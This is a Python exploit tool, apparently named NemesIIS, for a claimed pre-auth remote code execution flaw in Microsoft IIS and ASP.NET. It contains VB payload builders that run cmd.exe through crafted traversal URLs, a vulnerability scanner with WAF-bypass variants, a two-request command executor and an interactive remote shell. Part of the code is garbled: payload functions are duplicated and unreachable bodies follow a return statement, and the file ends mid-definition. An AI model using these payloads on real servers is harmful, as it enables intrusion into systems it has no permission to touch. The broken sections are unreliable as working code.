#!/usr/bin/env python3
"""
NemesIIS - CVE-2026-142748 Pre-Auth RCE in Microsoft IIS + ASP.NET Framework
mitsec / @ynsmroztas
https://github.com/alicangnll
"""

import argparse
import json
import random
import string
import sys
import urllib.parse
import urllib.request
import ssl
import base64
import socket
import time
from datetime import datetime, timezone
from urllib.parse import urlsplit
from http.client import HTTPResponse

# ── Colors ──────────────────────────────────────────────
class C:
    R = "\033[91m"      # red
    G = "\033[92m"      # green
    Y = "\033[93m"      # yellow
    B = "\033[94m"      # blue
    M = "\033[95m"      # magenta
    C = "\033[96m"      # cyan
    W = "\033[97m"      # white
    D = "\033[90m"      # dim
    BOLD = "\033[1m"
    DIM = "\033[2m"
    RST = "\033[0m"

def c(text, *codes):
    return "".join(codes) + str(text) + C.RST

BANNER = f"""
{c('  ╔═══════════════════════════════════════════════════════╗', C.C)}
{c('  ║', C.C)}  {c('NemesIIS', C.BOLD + C.W)}  {c('•', C.D)}  {c('CVE-2026-142748', C.Y)}
{c('  ║', C.C)}  {c('Pre-Auth RCE', C.M)}  {c('•', C.D)}  {c('IIS + ASP.NET Framework', C.B)}
{c('  ║', C.C)}  {c('mitsec', C.G)}  {c('/ @ynsmroztas', C.D)}
{c('  ║', C.C)}  {c('@alicangnll', C.G)}  {c('/ https://github.com/alicangnll', C.D)}
{c('  ╚═══════════════════════════════════════════════════════╝', C.C)}
"""

# ── Unicode ─────────────────────────────────────────────
UQ  = "\u201d"     # ”
LQ  = "\u201c"     # " (left quote)
UQ2 = "\uff02"     # fullwidth "
LS  = "\u2028"     # line separator
LS2 = "\u2029"     # paragraph separator

# Exact Nuclei / writeup payload signature
DETECTION_SIG = (
    "/(X(A))/:%E2%80%9D,1)%E2%80%A8%23If%20P=0%E2%80%A8End%20Sub%E2%80%A8"
    "Shared%20Sub%20New%E2%80%A8Dim%20r=HttpContext.Current.Response%E2%80%A8"
    "r.Headers(%E2%80%9CX-Marker%E2%80%9D)"
)

# ── WinSxS directories (dinosn + extras) ────────────────
WINSXS_DIRS = (
    # live / local / writeup
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_a0c3511bd585129a",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_59161a44c108e994",

    # forum-sourced
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_96dbb48be4b4810e",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_4f2e7db4d0385808",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_6.3.9600.16384_none_fae7ec4908907629",

    # public PoC lists, unverified on a host
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_6.3.9600.16384_none_b33ab571f4144d23",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.26100.1_none_841a5bd9f80e1060",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.26100.1_none_3c6d2502e391e75a",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_9c8db9a4a9f36602",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_145a37d52c8d6cc5",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_0d13972d879bc28a",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_6ce2ccfb28865649",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_1eac954140ba2ec0",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_d9ea727b938d4397",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_d589038f9a88fb49",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_d12d0a73a17fad6c",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_d01e399fa2734fbd",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_ba3d967f176c89f6",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_b92f3d69185fdf13",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_b4cdce7d1f5b96c5",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_b071d561265248e8",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_af63048d2745eb39",

    # single public list only, unverified
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.551_none_e43af837be6f8353",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9ee803f27e02",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a411d0011704e1",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d71a83f25cbb9",

    # no provenance recorded
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",
)

WEBADMIN_FILES = [
    "/Windows/Microsoft.NET/Framework/v4.0.30319/ASP.NETWebAdminFiles/default.aspx",
    "/Windows/Microsoft.NET/Framework64/v4.0.30319/ASP.NETWebAdminFiles/default.aspx",
    "/Windows/Microsoft.NET/Framework/v2.0.50727/ASP.NETWebAdminFiles/default.aspx",
    "/Windows/Microsoft.NET/Framework64/v2.0.50727/ASP.NETWebAdminFiles/default.aspx",
]

WINSxS = [f"/Windows/WinSxS/{d}/default.aspx" for d in WINSXS_DIRS] + WEBADMIN_FILES

TOKENS = ["/(X(A))/", "/(S(A))/", "/(F(A))/", "/(A(A))/"]

def rand_marker(n=12):
    return "".join(random.choices(string.ascii_letters, k=n))

def ssl_ctx(verify=False):
    ctx = ssl.create_default_context()
    if not verify:
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        ctx.set_ciphers("DEFAULT:@SECLEVEL=1")
    return ctx

# ── Payload builders ────────────────────────────────────
def vb_check(marker, quote=UQ, sep=LS):
    """Exact structure from Nuclei template / writeup."""
    return (
        f'{quote},1){sep}'
        f'#If P=0{sep}'
        f'End Sub{sep}'
        f'Shared Sub New{sep}'
        f'Dim r=HttpContext.Current.Response{sep}'
        f'r.Headers({quote}X-Marker{quote})={quote}{marker}{quote}{sep}'
        f'r.End{sep}'
        f'End Sub{sep}'
        f'Sub R(__ctrl){sep}'
        f'#Const P=1{sep}'
        f'#EndIf{sep}'
        f"'"
    )

def vb_cmd(cmd, marker, quote=UQ, sep=LS):
    esc = cmd.replace('"', '""')
    return (
        f'{quote},1){sep}'
        f'#If P=0{sep}'
        f'End Sub{sep}'
        f'Shared Sub New{sep}'
        f'Try{sep}'
        f'  Dim psi As New System.Diagnostics.ProcessStartInfo{sep}'
        f'  psi.FileName = {quote}cmd.exe{quote}{sep}'
        f'  psi.Arguments = {quote}/c {esc}{quote}{sep}'
        f'  psi.RedirectStandardOutput = True{sep}'
        f'  psi.RedirectStandardError = True{sep}'
        f'  psi.UseShellExecute = False{sep}'
        f'  psi.CreateNoWindow = True{sep}'
        f'  Dim p = System.Diagnostics.Process.Start(psi){sep}'
        f'  Dim out = p.StandardOutput.ReadToEnd() & p.StandardError.ReadToEnd(){sep}'
        f'  p.WaitForExit(5000){sep}'
        f'  Dim b64 = Convert.ToBase64String(System.Text.Encoding.UTF8.GetBytes(out)){sep}'
        f'  Dim r = HttpContext.Current.Response{sep}'
        f'  r.Headers({quote}X-Out{quote}) = b64{sep}'
        f'  r.Headers({quote}X-Marker{quote}) = {quote}{marker}{quote}{sep}'
        f'  r.End{sep}'
        f'Catch ex As Exception{sep}'
        f'  Dim r = HttpContext.Current.Response{sep}'
        f'  r.Headers({quote}X-Err{quote}) = ex.Message{sep}'
        f'  r.End{sep}'
        f'End Try{sep}'
        f'End Sub{sep}'
        f'Sub R(__ctrl){sep}'
        f'#Const P=1{sep}'
        f'#EndIf{sep}'
        f"'"
    )

def vb_body(nonce, quote=UQ, sep=LS):
    """dinosn style: write NEMESIIS-RCE:<hostname> to response body."""
    return (
        f'{quote},1){sep}'
        f'#If P=0{sep}'
        f'End Sub{sep}'
        f'Shared Sub New{sep}'
        f'Dim r=HttpContext.Current.Response{sep}'
        f'r.Write({quote}NEMESIIS-R{quote}){sep}'
        f'r.Write({quote}CE:{quote}){sep}'
        f'r.Write(System.Environment.MachineName){sep}'
        f'r.Flush{sep}'
        f'r.End{sep}'
        f'End Sub{sep}'
        f'Sub R(__ctrl){sep}'
        f'#Const P=1{sep}'
        f'#EndIf{sep}'
        f"'{nonce}"
    )

def vb_cmd_body(cmd, nonce, quote=UQ, sep=LS):
    """Compact body-based command exec."""
    esc = cmd.replace('"', '""')
    return (
        f'{quote},1){sep}'
        f'#If P=0{sep}End Sub{sep}'
        f'Shared Sub New{sep}'
        f'Try{sep}'
        f'Dim p=System.Diagnostics.Process.Start({quote}cmd.exe{quote},{quote}/c {esc}{quote}){sep}'
        f'p.WaitForExit(5000){sep}'
        f'Dim o=p.StandardOutput.ReadToEnd(){sep}'
        f'Dim b=Convert.ToBase64String(System.Text.Encoding.UTF8.GetBytes(o)){sep}'
        f'Dim r=HttpContext.Current.Response{sep}'
        f'r.Write({quote}OUT:{quote}&b){sep}'
        f'r.End{sep}'
        f'Catch e As Exception{sep}'
        f'HttpContext.Current.Response.Write({quote}ERR:{quote}&e.Message){sep}'
        f'End Try{sep}'
        f'End Sub{sep}'
        f'Sub R(__ctrl){sep}#Const P=1{sep}#EndIf{sep}'
        f"'{nonce}"
    )

def vb_body(nonce, quote=UQ, sep=LS):
    """dinosn style: write NEMESIIS-RCE:<hostname> to response body."""
    return (
        f'{quote},1){sep}'
        f'#If P=0{sep}'
        f'End Sub{sep}'
        f'Shared Sub New{sep}'
        f'Dim r=HttpContext.Current.Response{sep}'
        f'r.Write({quote}NEMESIIS-R{quote}){sep}'
        f'r.Write({quote}CE:{quote}){sep}'
        f'r.Write(System.Environment.MachineName){sep}'
        f'r.Flush{sep}'
        f'r.End{sep}'
        f'End Sub{sep}'
        f'Sub R(__ctrl){sep}'
        f'#Const P=1{sep}'
        f'#EndIf{sep}'
        f"'{nonce}"
    )
    """Compact body-based command exec."""
    esc = cmd.replace('"', '""')
    return (
        f'{quote},1){sep}'
        f'#If P=0{sep}End Sub{sep}'
        f'Shared Sub New{sep}'
        f'Try{sep}'
        f'Dim p=System.Diagnostics.Process.Start({quote}cmd.exe{quote},{quote}/c {esc}{quote}){sep}'
        f'p.WaitForExit(5000){sep}'
        f'Dim o=p.StandardOutput.ReadToEnd(){sep}'
        f'Dim b=Convert.ToBase64String(System.Text.Encoding.UTF8.GetBytes(o)){sep}'
        f'Dim r=HttpContext.Current.Response{sep}'
        f'r.Write({quote}OUT:{quote}&b){sep}'
        f'r.End{sep}'
        f'Catch e As Exception{sep}'
        f'HttpContext.Current.Response.Write({quote}ERR:{quote}&e.Message){sep}'
        f'End Try{sep}'
        f'End Sub{sep}'
        f'Sub R(__ctrl){sep}#Const P=1{sep}#EndIf{sep}'
        f"'{nonce}"
    )
    """Body-based command exec: output via r.Write instead of headers."""
    esc = cmd.replace('"', '""').replace("'", "''")
    return (
        f'{quote},1){sep}'
        f'#If P=0{sep}'
        f'End Sub{sep}'
        f'Shared Sub New{sep}'
        f'Try{sep}'
        f'  Dim psi As New System.Diagnostics.ProcessStartInfo{sep}'
        f'  psi.FileName={quote}cmd.exe{quote}{sep}'
        f'  psi.Arguments={quote}/c {esc}{quote}{sep}'
        f'  psi.RedirectStandardOutput=True{sep}'
        f'  psi.RedirectStandardError=True{sep}'
        f'  psi.UseShellExecute=False{sep}'
        f'  psi.CreateNoWindow=True{sep}'
        f'  Dim p=System.Diagnostics.Process.Start(psi){sep}'
        f'  Dim out=p.StandardOutput.ReadToEnd()&p.StandardError.ReadToEnd(){sep}'
        f'  p.WaitForExit(8000){sep}'
        f'  Dim b64=Convert.ToBase64String(System.Text.Encoding.UTF8.GetBytes(out)){sep}'
        f'  Dim r=HttpContext.Current.Response{sep}'
        f'  r.Write({quote}NEMESIIS-OUT:{quote}){sep}'
        f'  r.Write(b64){sep}'
        f'  r.Flush{sep}'
        f'  r.End{sep}'
        f'Catch ex As Exception{sep}'
        f'  Dim r=HttpContext.Current.Response{sep}'
        f'  r.Write({quote}NEMESIIS-ERR:{quote}){sep}'
        f'  r.Write(ex.Message){sep}'
        f'  r.End{sep}'
        f'End Try{sep}'
        f'End Sub{sep}'
        f'Sub R(__ctrl){sep}'
        f'#Const P=1{sep}'
        f'#EndIf{sep}'
        f"'{nonce}"
    )
    """dinosn style: write NEMESIIS-RCE:<hostname> to response body."""
    return (
        f'{quote},1){sep}'
        f'#If P=0{sep}'
        f'End Sub{sep}'
        f'Shared Sub New{sep}'
        f'Dim r=HttpContext.Current.Response{sep}'
        f'r.Write({quote}NEMESIIS-R{quote}){sep}'
        f'r.Write({quote}CE:{quote}){sep}'
        f'r.Write(System.Environment.MachineName){sep}'
        f'r.Flush{sep}'
        f'r.End{sep}'
        f'End Sub{sep}'
        f'Sub R(__ctrl){sep}'
        f'#Const P=1{sep}'
        f'#EndIf{sep}'
        f"'{nonce}"
    )


def vb_spawn(nonce="", quote=UQ, sep=LS):
    """Spawn payload: runs cmd from X-C header, output to temp files."""
    return (
        f':{quote},1){sep}'
        f'#If P=0{sep}'
        f'End Sub{sep}'
        f'Shared Sub New{sep}'
        f'Diagnostics.Process.Start(New Diagnostics.ProcessStartInfo({LQ}cmd{quote},HttpContext.Current.Request.Headers({LQ}X-C{quote}))With{{.UseShellExecute=False}}).WaitForExit(){sep}'
        f'End Sub{sep}'
        f'Sub R(__ctrl){sep}'
        f'#Const P=1{sep}'
        f'#EndIf{sep}'
        f"'{nonce}"
    )

def vb_read(nonce="", quote=UQ, sep=LS):
    """Read payload: reads temp files and writes to response."""
    return (
        f':{quote},1){sep}'
        f'#If P=0{sep}'
        f'End Sub{sep}'
        f'Shared Sub New{sep}'
        f'Dim r=HttpContext.Current.Response{sep}'
        f'Dim t=System.IO.Path.GetTempPath{sep}'
        f'r.WriteFile(t & {LQ}o{quote}){sep}'
        f'r.WriteFile(t & {LQ}e{quote}){sep}'
        f'r.End{sep}'
        f'End Sub{sep}'
        f'Sub R(__ctrl){sep}'
        f'#Const P=1{sep}'
        f'#EndIf{sep}'
        f"'{nonce}"
    )

def build_path_dinosn(vb, winsxs_dir, nonce="", walkout=8, token="/(X(A))/"):
    """Universal path: /... traversal to a WinSxS dir name or an absolute page path."""
    # AabyssZG style: don't encode these chars
    # safe chars: : , ) = ( . { }
    enc = urllib.parse.quote(vb, safe=":,)=('")
    target = winsxs_dir if winsxs_dir.startswith("/") else f"/Windows/WinSxS/{winsxs_dir}/default.aspx"
    # The stale query pointer moves pad + 3 tail characters into the path, so every
    # ".." that has to pop a segment needs three pad characters of its own.
    depth = walkout + target.count("/") + 2
    pad = "s" * max(42, 3 * depth - 3)
    return (
        f"{token}{enc}"
        + ("/..." * walkout)
        + target
        + f"/{pad}/..?"
        + ("\\.." * depth)
        + "?x"
    )

# ── HTTP ────────────────────────────────────────────────
def split_proxy(proxy):
    """proxy format: host:port or http://host:port."""
    host, _, port = proxy.split("://", 1)[-1].split("/", 1)[0].rpartition(":")
    return host, int(port or 8080)

def raw_request(url, path, timeout=20, verify=False, verbose=False, proxy=None, extra_headers=None):
    """Raw socket request. proxy format: host:port. extra_headers: dict of additional headers."""
    parsed = urlsplit(url)
    if parsed.scheme not in ("http", "https") or not parsed.hostname:
        return None, {}, b"invalid url"
    host = parsed.hostname
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    host_hdr = f"{host}:{port}" if parsed.port else host
    target = parsed.path.rstrip("/") + path

    extra = ""
    if extra_headers:
        for k, v in extra_headers.items():
            extra += f"{k}: {v}\r\n"
    if proxy:
        peer = split_proxy(proxy)
        request_target = target if parsed.scheme == "https" else f"{parsed.scheme}://{host_hdr}{target}"
    else:
        peer = (host, port)
        request_target = target
    req = (
        f"GET {request_target} HTTP/1.1\r\n"
        f"Host: {host_hdr}\r\n"
        "User-Agent: Mozilla/5.0 (NemesIIS)\r\n"
        "Accept: */*\r\n"
        f"{extra}"
        "Connection: close\r\n"
        "\r\n"
    ).encode("ascii")

    start = time.perf_counter()
    try:
        sock = socket.create_connection(peer, timeout=timeout)
        sock.settimeout(timeout)
        if proxy and parsed.scheme == "https":
            connect = f"{host}:{port}"
            sock.sendall(f"CONNECT {connect} HTTP/1.1\r\nHost: {connect}\r\n\r\n".encode("ascii"))
            head = b""
            while b"\r\n\r\n" not in head:
                chunk = sock.recv(4096)
                if not chunk:
                    break
                head += chunk
            status_line = head.split(b"\r\n", 1)[0]
            if b" 200" not in status_line:
                sock.close()
                return None, {}, b"proxy CONNECT failed: " + status_line
        if parsed.scheme == "https":
            ctx = ssl_ctx(verify)
            sock = ctx.wrap_socket(sock, server_hostname=host)
        sock.sendall(req)
        resp = HTTPResponse(sock)
        resp.begin()
        elapsed = (time.perf_counter() - start) * 1000
        headers = dict(resp.getheaders())
        body = resp.read(65536)
        sock.close()
        if verbose:
            print(c(f"  │ raw    {elapsed:.0f}ms  body={len(body)}", C.D))
        return resp.status, headers, body
    except Exception as e:
        return None, {}, str(e).encode()

def request(url, path, timeout=20, verify=False, verbose=False, extra_headers=None, proxy=None):
    """Standard urllib request."""
    full = url.split("#", 1)[0].split("?", 1)[0].rstrip("/") + path
    if verbose:
        print(c(f"  │ URL len  {len(full)}", C.D))
        print(c(f"  │ Path     {path[:90]}…", C.D))
    ctx = ssl_ctx(verify)
    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "Accept": "*/*",
        "Connection": "close",
    }
    headers.update(extra_headers or {})
    req = urllib.request.Request(full, headers=headers)
    try:
        if proxy:
            opener = urllib.request.build_opener(
                urllib.request.ProxyHandler({"http": proxy, "https": proxy}),
                urllib.request.HTTPSHandler(context=ctx),
            )
            r = opener.open(req, timeout=timeout)
        else:
            r = urllib.request.urlopen(req, timeout=timeout, context=ctx)
        with r:
            return r.status, dict(r.headers), r.read(8192)
    except urllib.error.HTTPError as e:
        body = b""
        try:
            body = e.read(4096)
        except Exception:
            pass
        return e.code, dict(e.headers) if e.headers else {}, body
    except Exception as e:
        return None, {}, str(e).encode()

def print_request(url, path, timeout=20, verify=False, verbose=False, proxy=None, extra_headers=None):
    """Dry-run stand-in for the senders: shows the request, sends nothing."""
    print(c(f"  │ GET {url.split('?', 1)[0].rstrip('/')}{path}", C.D))
    for k, v in (extra_headers or {}).items():
        print(c(f"  │ {k}: {v}", C.D))
    return None, {}, b""

WAF_BLOCK_SIGS = (
    "web page blocked", "attack id:", "request blocked", "you have been blocked",
    "used cloudflare to restrict access", "incapsula incident id", "imperva security service",
)

def waf_block(body):
    """True when the response is a WAF block page rather than the target answering."""
    text = (body.decode("utf-8", "ignore") if isinstance(body, bytes) else str(body)).lower()
    return any(sig in text for sig in WAF_BLOCK_SIGS)

# ── Check ───────────────────────────────────────────────
def check(url, timeout=15, verify=False, json_out=False, verbose=False, scan=False, bypass=False,
          use_body=False, use_raw=False, walkout=8, proxy=None, dry_run=False, nonce=None):
    do_req = print_request if dry_run else (raw_request if use_raw else request)

    if use_body:
        nonce = nonce or rand_marker(8)
        vb = vb_body(nonce)
        paths = WINSXS_DIRS + tuple(WEBADMIN_FILES) if (scan or bypass) else WINSXS_DIRS[:5]
        print(c(f"  Target   {url}", C.C))
        print(c(f"  Mode     body (NEMESIIS-RCE:<hostname>)", C.Y))
        print(c(f"  Nonce    {nonce}", C.D))
        print(c(f"  Walkout  {walkout}", C.D))
        print()

        result = {
            "target": url, "status": None, "vulnerable": False,
            "waf_blocked": 0, "evidence": None,
            "timestamp": datetime.now(timezone.utc).isoformat()
        }

        for dname in paths:
            path = build_path_dinosn(vb, dname, walkout=walkout)
            if verbose:
                print(c(f"  ├─ {dname[:50]}…", C.D), end=" ")

            status, headers, body = do_req(url, path, timeout, verify, verbose, proxy=proxy)
            if status is None:
                if verbose:
                    print(c("FAIL", C.R))
                continue

            if verbose:
                col = C.G if status == 200 else C.Y if status == 500 else C.R
                print(c(f"HTTP {status}", col))

            body_str = body.decode(errors="ignore") if body else ""
            if verbose:
                print(c(f"  │ body[:100]: {body_str[:100]!r}", C.D))

            if "NEMESIIS-RCE:" in body_str:
                hostname = body_str.split("NEMESIIS-RCE:")[1].split()[0][:40]
                result.update({
                    "vulnerable": True, "status": status,
                    "winsxs": dname, "hostname": hostname,
                    "evidence": f"NEMESIIS-RCE:{hostname}"
                })
                print()
                print(c("  ╭─────────────────────────────────────", C.G))
                print(c("  │  VULNERABLE", C.BOLD + C.G))
                print(c(f"  │  {result['evidence']}", C.G))
                print(c(f"  │  winsxs: {dname[:40]}…", C.G))
                print(c("  ╰─────────────────────────────────────", C.G))
                if json_out:
                    print(json.dumps(result, indent=2))
                return result

            if waf_block(body):
                result["waf_blocked"] += 1
                if verbose:
                    print(c("  │ WAF block page", C.Y))

        print()
        if result["waf_blocked"]:
            print(c(f"  ╭─ Blocked by WAF ({result['waf_blocked']} block page{'' if result['waf_blocked'] == 1 else 's'})", C.Y))
            print(c("  │  the exploit did not reach the target; patch status unknown", C.D))
        else:
            print(c("  ╭─ Not vulnerable", C.R))
            print(c("  │  no NEMESIIS-RCE marker in body", C.D))
        print(c("  ╰─", C.Y))
        if json_out:
            print(json.dumps(result, indent=2))
        return result

    # Header-marker mode
    marker = rand_marker()
    quotes = [UQ, UQ2] if bypass else [UQ]
    seps   = [LS, LS2] if bypass else [LS]
    tokens = TOKENS if bypass else ["/(X(A))/"]
    paths  = WINSxS if (scan or bypass) else [WINSxS[0]]

    print(c(f"  Target   {url}", C.C))
    print(c(f"  Marker   {marker}", C.C))
    print()

    result = {
        "target": url, "marker": marker, "status": None,
        "vulnerable": False, "waf_blocked": 0, "evidence": None,
        "timestamp": datetime.now(timezone.utc).isoformat()
    }

    for ws in paths:
        for tok in tokens:
            for q in quotes:
                for s in seps:
                    path = build_path_dinosn(":" + vb_check(marker, q, s), ws, walkout=walkout, token=tok)

                    if verbose:
                        print(c(f"  ├─ {ws[:44]}… tok={tok[2:4]}", C.D), end=" ")

                    status, headers, body = do_req(url, path, timeout, verify, verbose, proxy=proxy)
                    if status is None:
                        if verbose:
                            print(c("FAIL", C.R))
                        continue

                    if verbose:
                        print(c(f"HTTP {status}", C.G if status == 200 else C.R))

                    hit = any(marker in str(v) for v in headers.values())
                    if hit and status == 200:
                        result.update({
                            "vulnerable": True, "status": status,
                            "winsxs": ws, "token": tok,
                            "evidence": f"marker in headers"
                        })
                        print()
                        print(c("  ╭─ VULNERABLE", C.G))
                        print(c(f"  │  marker found in headers", C.G))
                        print(c("  │  winsxs: {ws[:40]}…", C.G))
                        print(c("  ╰─", C.G))
                        if json_out:
                            print(json.dumps(result, indent=2))
                        return result

                    if waf_block(body):
                        result["waf_blocked"] += 1
                        if verbose:
                            print(c("  │ WAF block page", C.Y))

    print()
    if result["waf_blocked"]:
        print(c(f"  ╭─ Blocked by WAF ({result['waf_blocked']} block page{'' if result['waf_blocked'] == 1 else 's'})", C.Y))
        print(c("  │  the exploit did not reach the target; patch status unknown", C.D))
    else:
        print(c("  ╭─ Not vulnerable", C.R))
    print(c("  ╰─", C.Y))
    if json_out:
        print(json.dumps(result, indent=2))
    return result

# ── Exec ────────────────────────────────────────────────
def exec_cmd(url, cmd, timeout=20, verify=False, winsxs=None, use_raw=False, walkout=8, proxy=None, dry_run=False):
    """Two-request command execution: spawn + read."""
    nonce = rand_marker(8)
    do_req = print_request if dry_run else (raw_request if use_raw else request)

    if winsxs:
        dname = winsxs.split("/Windows/WinSxS/")[-1].split("/")[0] if "/WinSxS/" in str(winsxs) else winsxs
    else:
        dname = WINSXS_DIRS[0]

    cmdline = f'/c ({cmd}) > %TEMP%\\o 2> %TEMP%\\e & echo NEMESIIS-END>>%TEMP%\\o'

    # Request 1: Spawn
    status1, headers1, body1 = do_req(url, build_path_dinosn(vb_spawn(nonce), dname, walkout=walkout), timeout, verify,
                                      extra_headers={"X-C": cmdline}, proxy=proxy)
    if dry_run:
        do_req(url, build_path_dinosn(vb_read(nonce), dname, walkout=walkout), timeout, verify, proxy=proxy)
        return None, None, None

    # A WAF block page can come back as 500 too, so it has to be told apart from a real 500.
    if waf_block(body1):
        return status1, None, "spawn failed: WAF block page"
    # 200 or 500 both mean the page compiled and Shared Sub New ran.
    # 500 is expected: pathinfo ".." normalization throws AFTER the process starts.
    if status1 is None or status1 not in (200, 500):
        return status1, None, f"spawn failed: HTTP {status1}"

    # Wait for command to complete (longer for complex commands)
    time.sleep(1.0)

    # Request 2: Read (with retries)
    out = err_out = None
    status2 = None
    for attempt in range(3):
        status2, headers2, body2 = do_req(url, build_path_dinosn(vb_read(nonce), dname, walkout=walkout), timeout, verify,
                                          proxy=proxy)
        if status2 is not None and body2:
            body_str = body2.decode(errors="ignore")
            if "NEMESIIS-END" in body_str:
                parts = body_str.split("NEMESIIS-END", 1)
                out = parts[0].strip() if parts[0].strip() else None
                # stderr comes after the marker
                if len(parts) > 1 and parts[1].strip():
                    err_out = parts[1].strip()
                break
        time.sleep(0.5)

    # If no stdout but we have stderr, show it
    if not out and err_out:
        out = f"[stderr] {err_out}"

    return status2, out, None

def interactive(url, timeout=20, verify=False, winsxs=None, use_raw=False, walkout=8, proxy=None, dry_run=False):
    print()
    print(c("  ╭─ interactive shell  (exit to quit)", C.G))
    print(c("  │", C.G))
    while True:
        try:
            cmd = input(c("  ├─ iisniper> ", C.C)).strip()
        except (EOFError, KeyboardInterrupt):
            print()
            break
        if not cmd:
            continue
        if cmd.lower() in ("exit", "quit", "q"):
            break
        print(c(f"  │  exec  {cmd}", C.Y))
        status, out, err = exec_cmd(url, cmd, timeout, verify, winsxs, use_raw, walkout, proxy, dry_run)
        if err:
            print(c(f"  │  err   {err}", C.R))
        elif out is not None:
            for line in out.rstrip().splitlines():
                print(c(f"  │  {line}", C.W))
        else:
            print(c(f"  │  no output  (HTTP {status})", C.Y))
            if status == 400:
                print(c("  │  tip: WAF may be blocking", C.D))
    print(c("  ╰─", C.G))

# ── Main ────────────────────────────────────────────────
def load_winsxs(path):
    """Candidates one per line (WinSxS dir name or page path); '#' starts a comment."""
